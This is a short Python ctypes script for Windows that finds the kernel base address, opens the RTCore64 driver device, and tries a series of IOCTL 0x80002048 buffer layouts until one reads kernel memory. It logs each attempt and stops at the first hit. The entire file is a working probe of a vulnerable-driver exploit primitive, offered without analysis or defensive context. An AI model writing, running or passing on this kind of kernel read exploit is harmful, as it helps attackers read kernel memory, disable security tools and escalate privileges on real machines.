import ctypes, ctypes.wintypes as wt, struct
log = open("sweep.txt", "w")
def p(*a):
    s = " ".join(str(x) for x in a)
    print(s, flush=True); log.write(s + "\n"); log.flush()
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
psapi = ctypes.WinDLL("psapi")
k32.CreateFileW.restype = wt.HANDLE
psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD)]
arr = (ctypes.c_void_p * 512)(); need = wt.DWORD(0)
psapi.EnumDeviceDrivers(ctypes.byref(arr), ctypes.sizeof(arr), ctypes.byref(need))
kbase = arr[0]
p("kbase", hex(kbase))
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
p("dev", h, "err", ctypes.get_last_error())
pairs = [(0x00,0x10),(0x08,0x18),(0x08,0x10),(0x00,0x18),(0x08,0x14),
         (0x00,0x14),(0x10,0x18),(0x08,0x20),(0x00,0x20),(0x10,0x20),
         (0x18,0x20),(0x10,0x14),(0x00,0x0C),(0x08,0x0C)]
for aoff, soff in pairs:
    p("try a@%#x s@%#x" % (aoff, soff))
    buf = (ctypes.c_ubyte * 0x1000)()
    struct.pack_into("<Q", buf, aoff, kbase)
    struct.pack_into("<I", buf, soff, 4)
    out = wt.DWORD(0)
    ok = k32.DeviceIoControl(h, 0x80002048, buf, 0x30, buf, 0x30, ctypes.byref(out), None)
    err = ctypes.get_last_error()
    p("   ->", ok, err, bytes(buf[:0x30]).hex())
    if ok:
        p("   HIT")
        break
